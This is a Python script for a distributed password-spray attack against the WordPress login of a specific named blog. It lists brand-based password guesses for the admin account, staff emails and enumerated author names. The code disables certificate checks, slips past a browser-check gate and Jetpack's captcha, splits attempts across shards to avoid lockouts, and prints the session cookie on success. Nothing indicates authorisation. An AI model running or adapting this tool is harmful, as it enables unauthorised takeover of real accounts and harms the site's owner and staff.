#!/usr/bin/env python3
# Distributed WP password spray for blog.thetonictech.com
# Usage: wp_spray.py <shard_index 1-based> <total_shards>
#        wp_spray.py --local <N>
import sys, re, time, ssl, hashlib, urllib.request, urllib.parse, urllib.error, http.cookiejar

BASE = "https://blog.thetonictech.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
TAG = "WPRESULT"
MAX_PER_SHARD = 5

BRAND = ["Cardtonic@2023","Cardtonic@2024","Cardtonic@2025","Cardtonic@2026","Cardtonic@123",
         "TheTonicTech@123","Thetonictech@123","Tonic@2025","Tonic@2026","Tonictech@2025",
         "Tonictech@2026","thetonictech@2025","thetonictech@2026","Me@Cardtonic.com25",
         "Cardtonic.#1","Cardtonic2024!","Admin@2026","Admin@123","Password@123","Password1#"]

PAIRS = []
def add(u, pwlist):
    for p in pwlist:
        PAIRS.append((u,p))

# ---- priority 1: admin account 'thetonictech' (full brand set) ----
add("thetonictech", BRAND)
add("thetonictech", ["Odogwu@2023","Odogwu@2024","Odogwu@2025","Odogwu@2026","Odogwu@2026!","TheTonicTech@2025","TheTonicTech@2026","Tonictech@2023","Tonictech@2024","Odogwu2024!","Thetonictech@2024"])
# ---- priority 2: admin via common admin emails ----
add("admin@thetonictech.com", ["Admin@2026","admin@2026","Password@123","Cardtonic@2024","Cardtonic@2025","TheTonicTech@123"])
add("thetonictech@thetonictech.com", ["Cardtonic@2024","Cardtonic@2025","Tonictech@2026","TheTonicTech@123","Cardtonic@2026"])
# ---- priority 3: known/likely staff emails with name-style + brand ----
add("emmanuel@thetonictech.com", ["Emmanuel@2026!","Tonictech@2026","Tonic@2026","Cardtonic@2024","TheTonicTech@123","Cardtonic@2025"])
add("ann@thetonictech.com", ["Annmbene@2026!","Tonictech@2026","Cardtonic@2024","TheTonicTech@123","Cardtonic@2025"])
add("samuel@thetonictech.com", ["samuel@2026!","Samuel@2026!","Tonictech@2026","Cardtonic@2024","TheTonicTech@123"])
add("adeniyi@thetonictech.com", ["Adebayo@2026!","Adeniyi@2026!","adeniyi@2026!","Tonictech@2026","Cardtonic@2024","TheTonicTech@123"])
add("david@thetonictech.com", ["David@123","David@2024","Cardtonic@2024","TheTonicTech@123","Cardtonic@2025"])
add("faith@thetonictech.com", ["Faith@123","Faith@2024","Faith@2025","Cardtonic@2024","TheTonicTech@123"])
add("oluwatimilehin@thetonictech.com", ["Oluwatimilehin@123","Timilehin@123","Cardtonic@2024","TheTonicTech@123","Cardtonic2024!"])
add("oluwatoniloba@thetonictech.com", ["Oluwatoniloba@2026","Tonictech@2026","Tonic@2026","Cardtonic@2024"])
add("glory@thetonictech.com", ["Glory@2026!","Glory@2025","Tonictech@2026","Cardtonic@2024"])
add("support@thetonictech.com", ["Support@2024","Support@2025","Cardtonic@2024","TheTonicTech@123"])
# ---- priority 4: other enumerated author slugs (login may equal nicename) ----
for s in ["adeniyi","samuel","ann-mbene","glory-pius","b","grandpa","samuel-sunday","kechi-marcus","paulzee","ubani-g","ifybaybeee","vince-notcarter","xyz","5g","blackie","diastema-m","e-s","uchechi-ikpe"]:
    add(s, ["Cardtonic@2024","TheTonicTech@123","Tonictech@2026","Cardtonic@2023","Cardtonic@2025"])

# dedupe preserving order
_seen=set(); PAIRS=[x for x in PAIRS if not (x in _seen or _seen.add(x))]

CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl): return None

def new_session():
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(NoRedirect(), urllib.request.HTTPSHandler(context=CTX),
                                     urllib.request.HTTPCookieProcessor(cj))
    op.addheaders = [("User-Agent",UA),("Accept-Language","en-US,en;q=0.9")]
    cj.set_cookie(http.cookiejar.Cookie(0,"hc_js_gate","1",None,False,"blog.thetonictech.com",
        False,False,"/",True,False,None,False,None,None,{}))
    return op, cj

def req(op, url, data=None, timeout=25):
    r = urllib.request.Request(url, data=data)
    try:
        resp = op.open(r, timeout=timeout)
        return resp.status, resp.read().decode("utf-8","replace"), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace"), e.headers
    except Exception as e:
        return -1, "EXC:"+repr(e), {}

def parse_form(html):
    d = {}
    m = re.search(r'(\d+)\s*&nbsp;\s*([+\-*xX])\s*&nbsp;\s*(\d+)\s*&nbsp;\s*=', html) or \
        re.search(r'(\d+)\s+([+\-*xX])\s+(\d+)\s*=', html)
    if m:
        a=int(m.group(1)); op=m.group(2); b=int(m.group(3))
        ans={'+':a+b,'-':a-b,'*':a*b,'x':a*b,'X':a*b}[op]
        d['jetpack_protect_num']=str(ans)
    h = re.search(r'name="jetpack_protect_answer" value="([^"]+)"', html)
    if h: d['jetpack_protect_answer']=h.group(1)
    t = re.search(r'name="jetpack_protect_login_attempt" value="([^"]+)"', html)
    if t: d['jetpack_protect_login_attempt']=t.group(1)
    return d

def is_gate(html):
    return ('Checking your browser' in html and 'Log In' not in html) or \
           ('One moment, please' in html and 'Log In' not in html)

def attempt(op, user, pwd, form_fields=None):
    if form_fields is None:
        code, html, hdr = req(op, BASE+"/wp-login.php")
        for _ in range(2):
            if not is_gate(html): break
            time.sleep(1.2)
            code, html, hdr = req(op, BASE+"/wp-login.php")
        if is_gate(html): return ('GATE', code, '', '', html)
        form_fields = parse_form(html)
    data = {"log":user,"pwd":pwd,"wp-submit":"Log In","redirect_to":BASE+"/wp-admin/","testcookie":"1"}
    data.update({k:v for k,v in form_fields.items() if not k.startswith('_')})
    body = urllib.parse.urlencode(data).encode()
    code, html, hdr = req(op, BASE+"/wp-login.php", data=body)
    sc = "; ".join(v for k,v in hdr.items() if k.lower()=="set-cookie")
    if code in (301,302,303) and ('wordpress_logged_in' in sc or 'wp-admin' in (hdr.get('Location','') or '')):
        return ('SUCCESS', code, sc, hdr.get('Location',''), html)
    if code == 429 or 'Too Many' in html:
        return ('RATE', code, sc, '', html)
    if 'too many failed login attempts' in html.lower():
        return ('JPBLOCK', code, sc, 'jp_too_many', html)
    if 'login_error' in html:
        m = re.search(r'<strong>Error:</strong>\s*([^<]{0,160})', html)
        e = m.group(1).strip() if m else 'login_error'
        if 'not registered' in html: return ('NOUSER', code, sc, e, html)
        return ('FAIL', code, sc, e, html)
    if is_gate(html): return ('GATE', code, sc, '', html)
    return ('OTHER', code, sc, html[:80].replace('\n',' '), html)

def main():
    args = sys.argv[1:]
    op, cj = new_session()
    if args and args[0] == "--local":
        n = int(args[1]) if len(args)>1 else 10
        pairs = PAIRS[:n]
    else:
        shard = int(args[0]); total = int(args[1])
        pairs = [PAIRS[i] for i in range(len(PAIRS)) if i % total == (shard-1)]
    print(f"{TAG} START args={args} total_pairs={len(PAIRS)} my_pairs={len(pairs)}", flush=True)
    form = None
    done = 0
    for idx,(u,p) in enumerate(pairs):
        if done >= MAX_PER_SHARD:
            print(f"{TAG} reached MAX_PER_SHARD={MAX_PER_SHARD}, stopping", flush=True); break
        st, code, sc, extra, html = attempt(op, u, p, form)
        done += 1
        gidx=PAIRS.index((u,p))
        pwdh=hashlib.sha1(p.encode()).hexdigest()[:10]
        print(f"{TAG} ATTEMPT n={done} gidx={gidx} user={u} pwdh={pwdh} status={st} code={code} extra={str(extra)[:120]}", flush=True)
        if st == 'SUCCESS':
            print(f"{TAG} HIT gidx={PAIRS.index((u,p))} user={u} pwdh={hashlib.sha1(p.encode()).hexdigest()[:10]} cookie={sc}", flush=True); return
        if st in ('RATE','JPBLOCK','GATE'):
            print(f"{TAG} STOP {st} after {done}", flush=True); return
        form = parse_form(html) if html else None
        time.sleep(2)

if __name__ == "__main__":
    main()
